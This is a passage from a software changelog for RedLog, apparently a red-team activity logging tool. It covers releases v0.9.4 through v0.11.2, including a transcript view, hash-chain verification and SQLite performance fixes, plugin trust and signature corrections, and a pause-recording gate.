- 494/494 unit (+4).
- 41/41 E2E, 1 skipped.

## v0.11.2 — 2026-08-10

**"I can't tell what I typed and what came back" — answered.** This closes the
original complaint that started `docs/timeline-io-visibility.md`, with the
transcript view (T5), the exchange folding (T4) and detail bodies for the two
sources that had none (T6).

### 1. Transcript — the Timeline read vertically

A new sidebar entry beside Timeline. Same events, same redaction masking, same
per-project scoping — laid out as a scrollable narrative instead of a forensic
track: one exchange per block, input above output.

The Timeline answers *when did this happen and what did it cause*. It is the
right shape for that and stays unchanged. It is the wrong shape for *what did I
type and what came back*, which is the question an operator asks when writing
an engagement up — and answering it meant clicking dots one at a time.

**Exchanges are folded (T4).** A `tool_call` and its `tool_result` are one
block, not two rows; likewise an HTTP request and its response. The pairing
rules mirror what the Timeline already knows — `tool_use_id` for agent turns,
`flow_id` for HTTP. Six events in the test render as four exchanges.

**Absence is stated, not implied.** A block whose output was never captured
says so, and says which kind of absence: `output not captured` (external shell,
no `redlog-run`), `not bracketed` (built-in session RedLog could not match to a
span), `recorded — N of session capture` (on disk, replay it on the Timeline),
`no response recorded` (a request whose response never arrived). This is the
same principle as `recording_paused` explaining a gap in the track: a blank
must never be ambiguous between "nothing happened" and "we did not look".

**Copy as Markdown** exports what is currently filtered. This is the one
report-adjacent thing RedLog can offer without becoming a reporting tool,
because it is a verbatim transcript and not an assessment — `docs/README.md`
still puts report writing downstream, and nothing here interprets, scores or
diffs.

### 2. Detail bodies for scanner and browser events (T6)

mitmproxy has been sending request params and a 2 KB `response_preview` all
along, and CDP has been sending console messages with stack traces. Neither had
a detail component, so the only way to read any of it was the raw-JSON toggle:
unformatted, redaction-masked, in a 120px box. Both now render like shell and
agent events do, and `ScannerDetail` distinguishes a body mitmproxy chose not
to store from one it never could (a non-textual content type).

### 3. ⌘9 is pinned to Settings

The shortcut list was `[...sidebar, 'settings']`, which worked while the
sidebar held eight entries. Transcript made it nine, so the list ran to ten —
and `parseInt(e.key)` only reaches 9, so **Settings silently lost its shortcut**
to whatever sat in ninth place. Settings is pinned separately in the sidebar
and documented as ⌘9 in the `?` sheet, so it keeps the slot; the sidebar takes
1..8 and the ninth entry has no number, which the operator controls by
reordering. The cheatsheet lists it explicitly now rather than inheriting it
from the concatenation.

### On the `io_ref` sidecar (T1)

Still unbuilt, and this release establishes it was never the blocker. Every
source already persists what it captures — the built-in terminal into `.cast`
(referenced from the chain since v0.9.6), `redlog-run` into inline streams,
mitmproxy into `response_preview`, agents into `full` / `output`. The sidecar
would raise those caps; it would not make anything visible that is not visible
now. Worth doing when a cap is the actual complaint, not before.

### Tested

- 489/489 unit.
- **41/41 E2E** (+1): the transcript folds a tool call with its result and an
  HTTP request with its response into single exchanges, renders a response body
  that previously had no UI at all, and labels uncaptured output as such.

## v0.11.1 — 2026-08-10

**A chain verify no longer locks out capture; the Timeline stops rendering
offscreen nodes; the HUD's expanded panel stops wrapping.**

### 1. A full chain verify blocked every captured event (AUDIT P1-1)

`verifyChainFullAsync` yields with `setImmediate` between chunks so the UI keeps
painting — but better-sqlite3's iterator holds its connection open across those
yields, and the library refuses `.run()` on a connection with a live iterator:

```
Error: This database connection is busy executing a query
```

So for the tens of seconds a large chain takes, **every capture write failed**:
REST returned 500, the shell hook spooled to `~/.redlog/pending/`,
capture-health went dark. Reproduced with 40 inserts against a 6000-row walk —
the first one threw.

The code comment argued this was safe "as long as no interleaving statement is
issued against the same DB". Background capture is exactly an interleaving
statement; the premise was wrong, not the reasoning. The walk now runs on its
own read-only connection, which WAL allows to proceed alongside the writer.

### 2. Timeline renders only what is near the viewport

Every cluster across the whole track was in the DOM regardless of where the
operator was looking. At max zoom the track is 12000px behind a ~1200px window,
so roughly 90% of the nodes existed only to be scrolled past — each an
absolutely-positioned div with a child, and dimmed ones stay in the tree at
opacity 0.15 rather than leaving it.

`x` is already computed in the clusters memo, so windowing is a numeric filter
over an array — far cheaper than the DOM it removes. The buffer is one viewport
either side, which is what keeps nodes from popping in during a drag.

Measured on a 13200px track: **400 nodes → 50**. Verified discriminating —
disabling the filter puts all 400 back and the new E2E fails.

### 3. HUD: the expanded panel's label column now scales with its text

The detail grid used a hard-coded 70px label column while its labels render at
`fs(11)`. At scale 1 "Last check" sat exactly on the boundary and wrapped to
two lines; at 1.25 and 1.5 every label wrapped. Present since the original
commit — not a regression, but it looked like one. The column is now `px(78)`,
tied to the same factor as the type, like the rest of the panel.

The keep-open toggle also goes back to a compact icon. Spelling out "KEEP OPEN"
made it the widest control in the row and squeezed the two mark buttons that
are the reason the row exists — v0.9.3 gave MARK the full width for good
reason. The label lives in the tooltip; the filled/hollow square and the border
colour carry the state. The two mark buttons go from 145px to 181px each.

### Tested

- 489/489 unit (+1): `test/chain-concurrency.test.ts` fires inserts *inside* a
  6000-row walk's iterator lifetime and asserts they land.
- 40/40 E2E (+2): the virtualisation node count, and HUD labels staying on one
  line at every scale the Settings UI offers.

## v0.11.0 — 2026-08-10

**No document in this repo now describes a security control that does not
exist.** That was the whole of this release. `docs/AUDIT-2026-08-08.md` had six
findings in its trust-model tier; every one is closed — either the control was
built, or the claim was corrected.

For a tool whose value proposition is "you can verify I am not lying to you", a
threat model that overstates its own defences is a defect of the same class as
a bug, and arguably worse: a bug fails visibly.

### 1. The registry index is untrusted, and now says so (P1-4)

`PLUGIN_MARKETPLACE.md` claimed *"`index.json` mutations without a valid
signature are rejected"*. They never were — there is no root key to check
against, `plugins.redlog.dev` was never registered, and TLS only proves the
bytes came from whoever holds the domain, which is exactly who an attacker
would need to be.

The real trust boundary was always one step later and does work: each tarball's
Ed25519 signature, verified against a key the **operator** pinned, with
privileged plugins refused outright without one. So the fix is to make the
index's status explicit rather than to build a lock for a door that does not
exist:

- **"Trust all suggested publishers" is gone.** That button was the actual
  hole: whoever controlled the index could advertise their own key, have it
  pinned in one click, and thereafter sign privileged plugins that passed every
  remaining check. Trust is now per-publisher.
- **The key fingerprint is shown next to each Trust button** — the string the
  operator is meant to compare against the publisher's own channel. It is
  computed in main from `publisher-trust.ts`, so it is byte-identical to what
  the trust store displays rather than a second implementation free to drift.
- **The unregistered default registry URL is gone.** A registry is a supply
  chain; there is no honest default to pick on the operator's behalf.

### 2. Revocations are a local blocklist, and are now called that (P1-5)

The docs described signed revocations arriving over the network and flipping
affected plugins to `needs-consent`. Nothing ever fetched them. Without a root
of trust that mechanism cannot be built honestly anyway — a fetched revocation
list is only as trustworthy as whoever served it, and a compromised publisher
will not revoke itself. `revocations.json` is documented as what it always was:
a blocklist the operator maintains.

### 3. `tailers` no longer runs before consent (P1-3)

`tailers` is in `PRIVILEGED_KEYS` — it makes RedLog `require()` plugin-supplied
code — but it was reached through `applyContributions`, which runs for anything
not `error`/`disabled`. The trust gate only guarded `host.start()`, so a plugin
sitting at `needs-consent` or `hash-changed` had its tailer module executed **in
the main process**, before the operator agreed to anything and with no
capability limits.

Latent, because a separate rule rejects non-bundled tailers. Both gates now
stay: bundled-only (third-party tailer isolation is still unbuilt — `parseUnit`
runs per transcript line and does synchronous fs I/O, which the per-call
`utilityProcess` model cannot absorb), **and** the trust check, because "we
shipped it" is not "the operator consented to this exact content".

### 4. Capture hook scripts are covered by the content hash (P2-1)

`codeFilesOf()` returned only `PRIVILEGED_KEYS`, so a 🟢 plugin's
`capture[].hookFile` sat outside the pinned hash — and that file is a shell
script the operator sources into their own `~/.zshrc`, which then runs on every
command they type. Its contents could change on an update with no hash change
and therefore no re-consent: precisely what content-hash pinning exists to
prevent, on the file with the broadest execution reach in the plugin model.
`collectFileRefs` already listed it for path-safety checks, so the omission was
in the hashing, not the parsing.

### 5. `vps-deploy.sh` refuses the primary token (P1-6)

It defaulted to pushing `~/.redlog/api-token` — the **primary** operator token,
which can create and revoke operators, rotate tokens, export the full evidence
bundle and read every loot row — to a red-team VPS, the most exposed asset in
an engagement. It also broke silently, since the primary token is rewritten on
every app start. It now refuses, and prints the `redlog-cli operators add`
command to mint a secondary.

### 6. The share Worker verifies uploaded bytes (P2-3)

`putBytes` wrote the request body into R2 under a sha256 key without checking
that the content hashed to it — the key was a label, not a claim. A comment
said the SHA was "re-verified on the next read", but that path only ran when R2
happened to hold a checksum, and the client never sent one. R2's own checksum
enforcement now does the comparison server-side, and a mismatch returns a
distinct error so an operator sees "corrupted or tampered with" rather than a
generic storage failure.

`CLOUD_SHARE_BUNDLE.md` separately claimed the Worker rejected bundles whose
sanitize counts disagreed with the manifest. It does not parse `bundle.json` at
all; the client-side review gate is the whole of that defence, and the doc now
says so.

### Tested

- 488/488 unit (+3): `tierOf` classifies a tailer contribution as privileged,
  and `needs-consent` / `hash-changed` plugins are refused before the
  `require()`.
- 38/38 E2E, 1 skipped. The marketplace publisher flow now also asserts the
  banner renders a real 16-byte fingerprint.

## v0.9.10 — 2026-08-10

**Settings reorganised; the three untested modules that touch evidence now have
tests.**

### 1. Ten Settings tabs down to eight

The tab strip had grown by accretion — a tab per feature, in the order the
features shipped. Reordered around the question the operator is asking:

> identity → what gets recorded → what's in bounds → exposure → display →
> external tools → retention → extensions

Two merges:

- **AI Agents → Capture.** The AI transcript tailer is a passive capture source
  exactly like the clipboard, the file watcher and the process monitor — all of
  which already lived in Capture. On its own it was a top-level tab holding
  three checkboxes, which made it look like a subsystem rather than one source
  among several. (Same reasoning that moved it onto the Capture Health card in
  v0.9.7.)
- **Marketplace → Plugins, as a sub-tab.** "What do I have" and "where do I get
  more" are one task, and an operator installing something moves between them
  constantly. Two of eight top-level slots for one task was the wrong trade.

### 2. Tests for the three modules that touch evidence

`docs/AUDIT-2026-08-08.md` §4 flagged these: *"One sends data to an external
SOC, the other deletes evidence from disk"* — and neither had a single test.
Nor did the bundle exporter, which produces the artefact an operator hands to a
client.

**`retention` (7 tests)** — keeps everything when `keepDays` is 0; prunes only
past the window; **writes one audit event per deletion**, so a reviewer finding
a missing `.cast` finds the row explaining it rather than an unexplained gap;
sweeps each directory against its own window; ignores files it does not own;
no-ops without an operator id.

**`deconfliction` (12 tests)** — runs a real HTTP server and asserts what
actually leaves the machine: only configured agent types and subtypes; the
event body withheld unless `includeData` is set (the test plants a secret in
`data` and asserts it is absent from the wire); the HMAC computed over the
exact bytes sent, including the `sha256=` prefix that is part of the wire
contract; batching; and that quitting mid-batch flushes rather than drops.

**`bundle-export` (10 tests)** — every file listed in the manifest exists and
matches its recorded sha256 and byte count; `manifest.sha256` covers
`manifest.json` exactly; `events.jsonl` is parseable line-by-line in insertion
order; the verifier and its OS wrapper ship with the bundle; agent transcripts
are **excluded by default** and included only on explicit opt-in; operator
token hashes never appear.

### 3. E2E updated for the merged tabs

`marketplace-flow.spec.ts` clicked a top-level Marketplace tab that no longer
exists. It now goes through Plugins first, via a named helper so the next tab
change has one place to fix.

### Tested

- **485/485 unit** (+29).
- 39/39 E2E, 1 skipped.

## v0.9.9 — 2026-08-10

**Profiled against a real 131k-event engagement.** v0.9.8 measured a synthetic
50k-row database; this round used a copy of an actual operator project — 131,833
events, 245 MB on disk, 151 MB of it in the `data` column, and **99.95% of the
rows are `agent`** (AI transcript turns, where `tool_result` averages 3.8 KB and
peaks at 107 KB). Row *count* was never the thing that mattered; total *bytes*
was, and a transcript-heavy project gets there two orders of magnitude sooner
than the earlier "fine until 1M rows" note assumed.

| Path | Before | After |
|---|---|---|
| `verifyRandomSample(100)` — every project open | **3,741 ms** | **8.9 ms** |
| `verifyRandomSample(50)` — every 5 minutes | **1,774 ms** | **5.8 ms** |
| `verifyLatestAnchor` | 141 ms | 2.9 ms |
| `computeChainHead` | 43 ms | 2.8 ms |

### 1. An OR that could not use an index — a 2-second freeze, four times an hour

The chain sample looks up each sampled row's predecessor:

```sql
WHERE created_at < ? OR (created_at = ? AND rowid < ?)
ORDER BY created_at DESC, rowid DESC LIMIT 1
```

`EXPLAIN QUERY PLAN` reports `SEARCH events USING INDEX idx_events_created_at`
for this, which is why it never looked suspicious. But SQLite cannot drive a
single index scan from an OR across two different predicates, and the fallback
reads the events table — which means paging in the entire `data` column.
**39.5 ms per lookup, one per sampled row.**

The row-value form is semantically identical and takes **0.6 ms for all 100**:

```sql
WHERE (created_at, rowid) < (?, ?)
```

That one query was the whole of `verifyRandomSample`. It runs synchronously on
the main process at every project open and on a 5-minute timer, so the app
froze for ~2 seconds four times an hour, indefinitely, on any engagement of
this size.

### 2. `ORDER BY RANDOM()` materialised every row

Sampling planned as `SCAN events | USE TEMP B-TREE FOR ORDER BY` — a random
key assigned to all 131k rows and the lot sorted, forcing the full `data`
column through the sort. Rowids are dense (the `no_delete_events` trigger
makes DELETE impossible), so the sample now draws random integers in
`[MIN(rowid), MAX(rowid)]` and fetches by primary key. When the request covers
the whole range it takes every rowid instead of drawing — coupon-collector
misses would otherwise verify fewer rows than exist, silently.

### 3. The sample verified hashes eagerly; the full walk had not since v0.7.1

`verifyRandomSample` built all six historical hash shapes into an array and
*then* called `.some()` on it, so every row paid five wasted SHA-256 passes
over its full body — any modern chain matches the first shape. `verifyRowHash`
has short-circuited newest-first since v0.7.1; only this path was left behind.
Both now share it.

### 4. Two more scans of the 151 MB data column

- `COUNT(*) WHERE hash IS NOT NULL` (the tail of `computeChainHead`) planned as
  a bare `SCAN`. A partial index — `ON events(created_at) WHERE hash IS NOT
  NULL` — lets the count walk index pages instead. 43 ms → 2.8 ms.
- `computeChainHead(maxEvents)` loaded the first N rows into an array to read
  its last element and length: 131k rows materialised to answer a question
  about one of them. Now `LIMIT 1 OFFSET N-1`.

### Note on method

Every one of these looked fine in the query plan or in a synthetic benchmark.
The OR in particular reported an index search and still degraded into a table
read. What found them was profiling the individual statements against a copy of
a real database, timing them in isolation, and being willing to discard two
wrong hypotheses (large `created_at` tie groups; eager hashing) before
measuring the one that mattered.

### Tested

- 456/456 unit (+2). `test/query-plans.test.ts` now also pins the prev-row
  lookup and the chain-head count. These regress *silently* — the query stays
  correct and only gets slow — so a plan assertion is the only thing that
  catches them.
- 38/38 E2E, 1 skipped.

## v0.9.8 — 2026-08-09

**Performance: profiled, then fixed.** Measured on a 50k-event database before
touching anything — the two worst offenders were not where the earlier audit
guessed, and one of them was catastrophic.

| Path | Before | After |
|---|---|---|
| `insertEvent` (steady state, per event) | **16.5 ms** | **0.107 ms** |
| Seeding 50k events | 143.6 s | 3.2 s |
| `getCaptureHealth` (repeat calls) | 23.4 ms | ~0 ms (cached) |
| `getCaptureHealth` (uncached) | 23.4 ms | 11.9 ms |
| Timeline `/` filter, 8 keystrokes at 100k events | 532 ms | 72 ms |

### 1. The dedup window was sorting the whole table, on every insert

`insertEvent` looks back 2 seconds for a duplicate command. The query
(`agent_type IN ('shell','agent') AND timestamp >= ? ORDER BY timestamp DESC
LIMIT 20`) planned as:

```
SEARCH events USING INDEX idx_events_type (agent_type=?) | USE TEMP B-TREE FOR ORDER BY
```

Neither single-column index could serve both halves, so SQLite took every
`shell` row — 43k of them at this size — and sorted them in a temp B-tree to
find twenty. **2.8 ms per insert, and it grows with the table.** At 200
events/s (a running scan) that alone is more than three seconds of
main-process work per second of capture; the app cannot keep up, and every
capture path is synchronous.

A composite `(agent_type, timestamp DESC)` index makes the ordering come from
the index. The dedup query drops from 2.805 ms to 0.019 ms, and `insertEvent`
end-to-end from 2.714 ms to 0.121 ms. The index is created by the same
idempotent DDL as the others, so existing projects pick it up on open.

For the record, the rest of `insertEvent` was never the problem: Ed25519
signing is 0.009 ms and the prev-hash lookup 0.002 ms.

### 2. Capture health ran eleven full-bucket scans per call

Each source probe was `SELECT MAX(timestamp) ... WHERE agent_type = ? AND
json_extract(data,'$.source') = ?`. `MAX()` is an aggregate, so SQLite must
visit every row matching the WHERE clause — and no index can serve a
`json_extract`, so each of the eleven probes scanned the whole agent_type
bucket. 23 ms per call, on the Dashboard poll, the StatusBar, every REST
`/api/status`, and every agent calling `redlog_status` (which the shipped
skill tells them to do at session start).

Two changes: `ORDER BY timestamp DESC LIMIT 1` instead of `MAX()`, so the new
composite index walks newest-first and stops at the first row satisfying the
json filter; and a 750 ms result cache, since the reading is a freshness
readout with a ten-minute active window.

The cache is dropped by everything that changes what the readout says —
`configureCaptureHealth`, `noteDbError` / `clearDbError`, `noteSampleBroken` /
`noteSampleOk` / `clearSampleBroken`, `invalidateHooksCache`. A broken chain
sample has to go dark on the very next read, not after the TTL; the
chain-sampling tests caught this when the first version of the cache lacked
the invalidation.

### 3. Timeline filtering rebuilt every haystack on every keystroke

`filterMatches` listed `filterQuery` in its deps, so each character retyped a
nine-element array, joined it, lowercased it and called `eventTitle()` (which
slices and replaces) — for every event. The searchable text now builds once
per event set, and the query is debounced 120 ms. Typing "nmap -sV" over 100k
events: 532 ms → 72 ms of scanning, and the debounce collapses eight scans
into one.

### Not changed

`verifyChainFull` (648 ms at 50k) and the 100k-row export path (181 ms) are
still synchronous on the main process. Both are deliberate operator actions
rather than hot paths, and the chain walk has an open concurrency defect
(AUDIT P1-1) that should be fixed in the same pass. Filed, not rushed.

### Tested

- 454/454 unit (+4): `test/query-plans.test.ts` asserts both hot queries are
  index-served and free of temp B-tree sorts — they stay correct when they
  regress, so only a plan assertion catches it. Plus cache-invalidation
  coverage.
- 38/38 E2E, 1 skipped.

## v0.9.7 — 2026-08-09

**Capture Health becomes an exception report; HUD marking splits in two.**
Also reverts the v0.9.4 HUD geometry changes — the operator reported the
v0.9.3 HUD as correct and the changed one as wrong, so the three files went
back to v0.9.3 verbatim.

### 1. Capture Health lists problems, not inventory

The card listed all eight sources unconditionally, so the healthy majority
pushed the one broken row out of a glance — the opposite of what an "is
anything wrong?" panel is for. It now shows **only sources that are switched
on but not delivering**. Everything working, and everything deliberately off,
collapses into one line. An "all sources (N)" toggle opens the full inventory.

### 2. Installed and enabled are separate axes

`installed` (the hook exists on disk) and `enabled` (the operator switched it
on) were conflated into one `installed?: boolean`, so "never turned on" and
"turned on but silent" both rendered as grey `idle`. `SourceState` gains
`off`, and each source now carries `hookId` (what an install button acts on)
and `configPath` (what a switch writes). The inventory view offers both
controls per row.

A switched-off source no longer drags the verdict to `partial`. Disabling e.g.
the process monitor after it had once fed used to pin the verdict there
forever, which trains operators to ignore the one indicator that is supposed
to mean something.

### 3. Three missing sources, one retired, one merged

- **Added**: AI agent transcripts, clipboard, screenshots. None of them
  appeared on this card — an operator could have the transcript tailer off and
  the readout would still say healthy.
- **Removed**: the `claude-code` row. That hook was retired in v0.7.3 (the
  script is a no-op stub, its `detectHooks()` entry is commented out), so it
  could never report `installed` and rendered as a permanent idle with an
  Install button that did nothing. The tailer row covers Claude Code — and
  Codex, and OpenCode — properly.
- **Merged**: DNS folds into the mitmproxy row. Both are served by
  `hooks/mitmproxy-addon.py`, switched by how `mitmdump` is run; two rows
  implied two things to install and left one permanently grey for everyone not
  running DNS mode.

### 4. HUD: quick mark vs detailed mark

The single MARK button called `overlay:quickMark`, which opens the marker
dialog **in the main window** — raising and focusing it. That is the one thing
a heads-up display should not do to note that something just happened. Now two:

- **quick** (`⚡`) — a timestamped marker straight into the chain via a new
  `overlay:instantMark`. No dialog, no focus change; the button confirms
  inline with `✓ marked` for 1.4s, since with nothing else moving on screen
  there would otherwise be no sign it worked. Marked `source: 'hud-instant'`
  so a reviewer knows a bare title is intentional rather than lost.
- **detail** (`✎`) — the previous behaviour, for when a title, notes and
  severity are worth stopping for.

The pin toggle beside them always controlled the 8-second auto-collapse, but a
bare `📌` did not say so. Relabelled `▢ / ▣ keep open`.

### 5. HUD geometry reverted to v0.9.3

v0.9.4 changed three things about HUD sizing and position: width measured from
`scrollWidth` instead of a formula, the compact bar's `overflow: hidden`
removed, and the x-anchoring made symmetric. The operator reported the result
as "opens expanded, wrong size, wrong position", and confirmed v0.9.3 was
correct. `OverlayApp.tsx`, `windows.ts` and the `overlay:autosize` handler are
back to v0.9.3 **verbatim** (diff-verified).

`e2e/hud-overlay.spec.ts` now *characterises* v0.9.3's actual behaviour rather
than asserting what a fix ought to do — including the leftward x drift on
repeated width changes, which is real but is filed in
`docs/AUDIT-2026-08-08.md` instead of patched blind. The scale-1.5 clipping
test is skipped for the same reason: its fix was part of the reverted change.

### 6. macOS install instructions were wrong

The README said to right-click → **Open** past Gatekeeper. Since macOS 15 that
path is gone for unsigned apps, and the quarantine flag surfaces as
*"RedLog is damaged and can't be opened"* — which reads as a corrupt download
rather than a security prompt. Builds are ad-hoc signed and not notarised, so
the working instruction is `xattr -dr com.apple.quarantine /Applications/RedLog.app`,
or **Privacy & Security ▸ Open Anyway**.

### Tested

- 450/450 unit (+3: the off-state, the verdict no longer tipping on a disabled
  source, and DNS folding into mitmproxy).
- 38/38 E2E, 1 skipped (see §5).
- i18n 794/794 aligned.

## v0.9.6 — 2026-08-09

**Command output becomes visible, and the runtime-`require` family is
closed.** First half of the I/O visibility plan in
`docs/timeline-io-visibility.md` (T2 + T3): the built-in terminal's output was
already on disk in the session `.cast`, but nothing in the UI said so until
you clicked through to a replay, and nothing distinguished "this command
printed nothing" from "we never captured what it printed".

### 1. `command_end` brackets its own output (T2)

A built-in-terminal `command_end` now carries:

```jsonc
"io": { "stream": "cast", "ref": "<session>.cast", "off": 8421, "len": 166 }
```

The offsets come from the live cast write position, which `terminal-manager`
already maintains for its size cap — so stamping is **O(1)**. Re-deriving the
window by time on each `command_end` would re-stream a growing prefix of the
file, which is O(n²) over a session.

`readCastRange()` reads that span directly, and the replay endpoint prefers it
over the time-window path (kept as the fallback for pre-v0.9.6 events and for
pairs that could not be bracketed). Reading a command's output is now O(len)
instead of O(file prefix).

The v0.6.47 invariant holds: **bytes stay on disk, only the reference enters
the chain.** In-chain stdout was reverted back then because TUI output blew
past any cap and the hash ended up covering ANSI noise; an `io` reference
reintroduces none of that. A test asserts the stamped object contains no
output text.

### 2. Absence is stated, not implied (T3)

The detail panel for a shell `command_end` used to show exit code and duration
and nothing else, so an empty panel meant either outcome. It now says which:

- **output recorded** — with the size of the session-capture span, and the
  replay control below to read it;
- **output not captured** — external shells record the command only; the note
  names `redlog-run` as the wrapper that does capture streams;
- **output not bracketed** — a built-in session RedLog could not match to a
  span, pointing at the full-session replay instead.

On the track itself, a single shell `command_end` dot gains a 3px notch when
output was recorded (amber when nothing was captured) and a red outline when
`exit_code != 0`. Two channels of texture rather than more colour — the 18
lane hues are already past what is reliably distinguishable.

**What this deliberately does not claim.** `io.len` is the span of the *cast*,
not the size of the output: it includes the shell's echo of the command line
and the JSON framing of each write, so even `true` brackets ~150 B.
Distinguishing "printed nothing" from "printed something" would mean reading
and ANSI-stripping the range on every command — exactly the per-command cost
the byte offsets exist to avoid. The label says "of session capture" and the
real output byte count appears once the replay is expanded. An earlier draft
of this release showed it as an output size and claimed a "no output" state
that could never fire; both were wrong and were removed before shipping.

### 3. The runtime-`require` family is closed (AUDIT P0-7)

v0.9.4 P0-4 treated `require('../core/retention')` as a one-off. It was not.
Four more turned up in the same shape — surviving verbatim into `out/main/`,
resolving against directories rollup never emitted, each swallowed by a
surrounding `catch`:

| Site | What silently stopped working |
|---|---|
| `chain-anchor.ts` | **`system.anchor_failed` was never written.** `audit-trail.md` lists it as a drift signal, and v0.6.88 added it precisely because "an anchor failure is currently silent". In every packaged build, it stayed silent. |
| `terminal-manager.ts` | **`recoverOrphanSessions()` always returned 0.** A terminal killed by a crash never got its synthetic `session_end`, so its cast SHA-256 was never recorded and the timeline showed a session that never closed. |
| `cloud-share.ts` | `projectDirSafe()` always fell to its `~/.redlog/no-project` fallback, so share previews counted screenshots and casts in the wrong directory. |

Unit tests could not catch any of it — they import modules directly and never
touch the bundle. `test/cloud-share.test.ts` had gone further and *encoded*
the bug: a comment explained that `require()` bypasses `vi.mock`, so its
fixtures were written into the fallback path. That test now asserts the
correct behaviour.

`test/bundle-requires.test.ts` scans `out/main/` and fails on any relative
`require()` that does not resolve to an emitted file — closing the family
rather than the instances.

### Tested

- 447/447 unit (+1: bundle integrity).
- **37/37 E2E** (+4): `e2e/command-io.spec.ts` drives a real pty — spawns a
  built-in terminal, runs a command, and asserts the `io` range lands in the
  chain, carries no output text, and resolves back to the command's own output
  through the replay endpoint. None of it is reachable from a unit test: the
  offsets come from a live cast write position.
- i18n 771/771 aligned.

## v0.9.5 — 2026-08-09

**Pause now means "do not record".** The README promised that daily/hobby work
stayed off the audit chain while paused. It did not: the gate lived only on
`eventBus.publish()`, so a paused RedLog still wrote every event into the DB
and the hash chain — it muted the UI feed and the deconfliction webhook and
nothing else. `RELEASE_CHECKLIST` §17 has said "no new events added while
paused" the whole time, so this closes the gap between the documented
behaviour and the code rather than changing the design.

### 1. The gate moved to the single write point

`insertEvent()` now drops passive capture while paused. Enforcing it there
instead of at the 46 call sites across 14 files means no capture source can
forget — the shell preexec hook and the mitmproxy addon are covered without
either of them learning about recording state, which also removes the race
between "hook checks" and "row is written".

Two lanes stay exempt (`PAUSE_EXEMPT_AGENT_TYPES`):

- **`system`** — RedLog's audit trail about itself and the environment
  (`recording_paused`, `config_changed`, `sanitized`, `secret_revealed`,
  `*_pruned`, `ip_transition`, `opsec_state_changed`, `chain_sample_broken`).
  Dropping these would leave the pause itself unrecorded, and a gap in the
  timeline has to stay explainable — that is the premise the whole log rests
  on.
- **`marker`** — someone deliberately writing something down is not passive
  capture. This generalises the rule `screenshot-agent` already applied
  locally: ambient triggers pause, an explicit manual capture does not.

`bypassPause` covers the remaining deliberate action, the manual screenshot
trigger, which otherwise wrote its JPEG to disk and then silently lost its
event row.

### 2. `POST /api/events` bails before any derivation — and answers 2xx

Two things had to be true at the HTTP surface:

- **Bail early.** The `insertEvent` gate alone would drop the main row, but the
  shell normalisation ahead of it emits its own — `scope_violation`, `loot`,
  `pivot`, `cleanup`, `file_transfer`. A `scope_violation` names the target
  host of a command that was never recorded, so the paused request now returns
  before any detector runs.
- **Answer 200, not an error.** `shell-preexec-hook.sh` posts with `curl -sf`,
  which treats any non-2xx as failure and spools the payload to
  `~/.redlog/pending/` — and RedLog replays that spool on the next project
  open. A refusal that looked like a failure would have put every paused
  command into the chain minutes later. The paused path returns
  `200 {ok, recording: false, skipped}`.

### 3. Pause/resume rows name their origin

Pause genuinely suppressing capture makes `redlog_recording` sharper than it
was: an agent holding a token can now go properly dark, and the two bracketing
`system` rows are the only trace. `eventBus.pause()` / `.resume()` take a
source, and the event carries it — `ui` (operator at the keyboard, button /
tray / ⌘.), `api` (redlog-cli or another local REST client) or `mcp` (an agent
calling the tool). With the `operator_id` already resolved from the token, a
reviewer can now tell an operator pausing from an agent pausing itself.

The capability is kept rather than removed: an operator may legitimately want
an agent to pause capture. Making it attributable is the right control here,
not making it impossible.

### 4. Docs

`README.md` replaces the "two-gate hook privacy" bullet, which described only
the Claude Code path, with an accurate pair: what pause covers now (every
source, at the write point), and the fact that cwd exclusion applies to the
transcript tailer and the Codex / OpenCode hooks but **not** to the shell
preexec hook. `audit-trail.md` and `event-schema.md` document the `source`
field and the exempt lanes.

### Tested

- **446/446 unit** (+7): `test/pause-gate.test.ts` covers the exempt set, the
  13 passive lanes being dropped, `bypassPause`, and prev_hash linking
  straight through a pause — dropping rows before insert never breaks the
  chain.
- **33/33 E2E** (+7): `e2e/recording-pause.spec.ts` drives the real HTTP
  surface — the 200-not-error contract with an empty spool dir, no derived
  events leaking a paused command's host or credentials, `system` + `marker`
  still landing, and all three toggle origins (`ui` / `api` / `mcp`) labelled
  correctly.
- A/B verified: disabling the gate makes the paused POST answer 201 instead of
  200-skipped, and the test catches it.

## v0.9.4 — 2026-08-09

**Five P0 defects, every one of them silent.** A full-tree review produced a
standing audit (`docs/AUDIT-2026-08-08.md`); this release clears its P0 tier.
The through-line is that none of these were reachable from the unit suite —
two live in the main-process startup path, one only reproduces against the
bundled build, and three are renderer geometry. Every fix ships with an E2E
test that was confirmed to fail against the pre-fix build.

### 1. Agent-tailer path exclusions never applied (P0-1)

`src/main/index.ts` called `os.homedir()` while importing only
`{ homedir } from 'os'` — no `os` binding exists, so the call threw
`ReferenceError` on every `startProject()` and a bare `catch {}` swallowed it.
`excludedPaths` / `watchPaths` were therefore permanently `[]`: every path an
operator excluded in Settings ▸ Integrations was ignored by the transcript
tailer. The shell hook reads the same file itself, which is why the feature
looked alive for several releases.

The catch now logs anything that is not a `SyntaxError` — a gate that fails
open must not fail quietly.

### 2. Timeline lanes clipped with no scrollbar (P0-2)

The lane stack was `overflow-hidden` with a 36px floor per lane. 18 lanes need
648px + a 28px axis; after the header, minimap and event list a 1080p window
leaves the track ~400px, so roughly the bottom third — `scope`, `process`,
`system` — was cut off with no scrollbar and no indication. Scope violations,
a headline feature, could be invisible.

The overflow moved to the shared parent of the labels and the track (putting
it on the track alone would slide the lanes out from under their labels).
While the stack overflows, `deltaY` drives the vertical axis and `shift+wheel`
keeps the horizontal scroll it does otherwise; with no overflow — the common
case — wheel behaviour is unchanged.

### 3. Markers rendered outside the track (P0-3)

The time domain came from `events[0].timestamp` / `events[last].timestamp`,
but dots are positioned with `displayTs()`, which honours a marker's
`atTimestamp` override. A marker dropped outside the current event range got a
negative `toX()` or one past `TRACK_W` and vanished. Measured against the
pre-fix build: a marker 30 minutes ahead rendered at **x=30976 on a 2200px
track**. The domain is now an O(n) scan of `displayTs` — same order as the
`bins` / `laneEvents` memos that already re-run on every change. The minimap
histogram bins on `displayTs` too, so it agrees with the track.

### 4. Retention never ran in a packaged build (P0-4)

`sweepRetention` was loaded through a runtime `require('../core/retention')`.
Rollup cannot see through it, so the module was never bundled and the literal
require survived into `out/main/index.js`, resolving against a non-existent
`out/core/`. Every `startProject()` threw `MODULE_NOT_FOUND`:

```
[retention] sweep failed: Error: Cannot find module '../core/retention'
```

`terminal.castKeepDays` and `screenshots.keepDays` had no effect in any shipped
build — `.cast` files (up to 50 MB each) and screenshots grew without bound,
